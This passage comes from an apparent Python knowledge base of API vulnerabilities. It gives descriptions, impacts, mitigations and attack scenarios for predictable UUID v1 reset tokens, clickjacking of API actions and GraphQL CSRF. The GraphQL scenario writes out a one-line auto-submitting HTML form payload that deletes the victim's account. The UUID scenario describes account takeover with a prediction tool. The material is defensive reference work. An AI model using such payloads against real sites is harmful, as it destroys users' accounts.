            "invitation links), predictability allows enumeration and unauthorized access. Even partial "
            "predictability (narrowing the search space from 2^122 to 2^32) makes brute force feasible. "
            "Tools like sandi exist specifically to predict UUID v1 values."
        ),
        "mitigations": [
            "Always use UUID v4 (random) for any security-sensitive identifier",
            "Audit codebases for UUID v1 / UUID v2 usage; migrate to UUID v4",
            "If existing UUID v1 identifiers exist, treat them as guessable and add server-side authorization checks",
            "Use cryptographic random tokens (32+ bytes from a CSPRNG) for password reset and invitation links",
            "Test with sandi or similar UUID prediction tools to verify migration",
        ],
        "cwe_ids": ["CWE-330", "CWE-340"],
        "owasp_refs": ["API1:2023"],
        "cve_ids": [],
        "scenario": (
            "A SaaS app uses UUID v1 for password reset tokens. An attacker requests a password reset "
            "for their own account, gets the UUID v1 token. They then request a reset for the victim's "
            "email and use sandi to predict the victim's likely UUID v1 token (generated near the same "
            "time on the same MAC address), brute-forcing the search space and taking over the victim's account."
        ),
        "references": [
            "https://github.com/intruder-io/sandi",
        ],
        "tags": ["uuid", "predictability", "bola", "api"],
    },
    {
        "slug": "api-clickjacking-on-iframe-actions",
        "title": "API Endpoints Triggerable via Same-Site Clickjacking",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "Medium",
        "platform_tags": ["api", "web"],
        "description": (
            "APIs that rely on cookie-based authentication and don't verify the request originated from "
            "an intended UI can be triggered via clickjacking when the application's UI is framed by an "
            "attacker-controlled site. Without X-Frame-Options or CSP frame-ancestors, the attacker "
            "overlays UI controls and tricks users into clicking — invoking sensitive API endpoints. "
            "Even with CSRF tokens, if those tokens are obtainable from rendered HTML in framed pages, "
            "the protection can be bypassed."
        ),
        "impact": (
            "Clickjacking-triggered APIs can perform any state-changing action the user could perform: "
            "deletions, money transfers, role changes, posting content. Combined with phishing pretexts "
            "('Click here to win!'), the success rate is high. Banking, social media, and SaaS APIs "
            "are common targets for clickjacking-based account modification."
        ),
        "mitigations": [
            "Set X-Frame-Options: DENY or SAMEORIGIN on all UI pages",
            "Set Content-Security-Policy: frame-ancestors 'none' for sensitive pages",
            "Use SameSite=Strict or SameSite=Lax cookies to prevent cross-site request inclusion",
            "Require explicit user re-authentication for high-value operations (no silent triggering)",
            "Implement frame-busting JavaScript as defense-in-depth (recognising it can be bypassed)",
        ],
        "cwe_ids": ["CWE-1021", "CWE-352"],
        "owasp_refs": ["API8:2023"],
        "cve_ids": [],
        "scenario": (
            "An admin dashboard at admin.app.com lacks X-Frame-Options. An attacker creates a page "
            "framing the dashboard's 'Delete User' confirmation button, overlaid with a fake 'Click "
            "to Subscribe' button. An admin clicks the visible button while logged in, triggering the "
            "delete API call via the iframe and removing a user account."
        ),
        "references": [
            "https://owasp.org/www-community/attacks/Clickjacking",
        ],
        "tags": ["clickjacking", "frame-options", "api", "web"],
    },
    {
        "slug": "api-graphql-csrf",
        "title": "GraphQL CSRF via Form-URL-Encoded Requests",
        "category_slug": "api",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["api", "web"],
        "description": (
            "GraphQL endpoints commonly accept POST requests with Content-Type: application/json. Browsers "
            "treat application/json as a 'non-simple' content type that triggers a CORS preflight, "
            "providing some CSRF protection. However, many GraphQL servers also accept "
            "Content-Type: application/x-www-form-urlencoded or text/plain — both 'simple' content types "
            "that browsers can send cross-origin without preflight. An attacker can construct an HTML "
            "form that submits a GraphQL mutation cross-origin, executing it with the victim's cookies."
        ),
        "impact": (
            "GraphQL CSRF can trigger mutations: changing email/password, deleting data, transferring "
            "ownership, modifying permissions. Because GraphQL APIs typically expose many mutations "
            "behind a single endpoint, the impact surface is broad. Combined with server-side query "
            "introspection, attackers can identify the most damaging mutations to target."
        ),
        "mitigations": [
            "Reject GraphQL requests that don't use Content-Type: application/json",
            "Require a CSRF token for all GraphQL mutations",
            "Enforce SameSite=Strict on session cookies",
            "Disable GraphQL introspection in production",
            "Reject GraphQL queries with Content-Type other than application/json at the gateway",
        ],
        "cwe_ids": ["CWE-352"],
        "owasp_refs": ["API8:2023"],
        "cve_ids": [],
        "scenario": (
            "A GraphQL endpoint accepts both application/json and form-urlencoded. An attacker hosts "
            "a page with: <form action='https://target.com/graphql' method='POST' enctype='application/x-www-form-urlencoded'>"
            "<input name='query' value='mutation{deleteAccount}' /></form><script>document.forms[0].submit()</script>. "
            "A logged-in victim visiting the page deletes their own account."
        ),
        "references": [
            "https://blog.doyensec.com/2021/05/20/graphql-csrf.html",
        ],
        "tags": ["graphql", "csrf", "api"],
    },
]
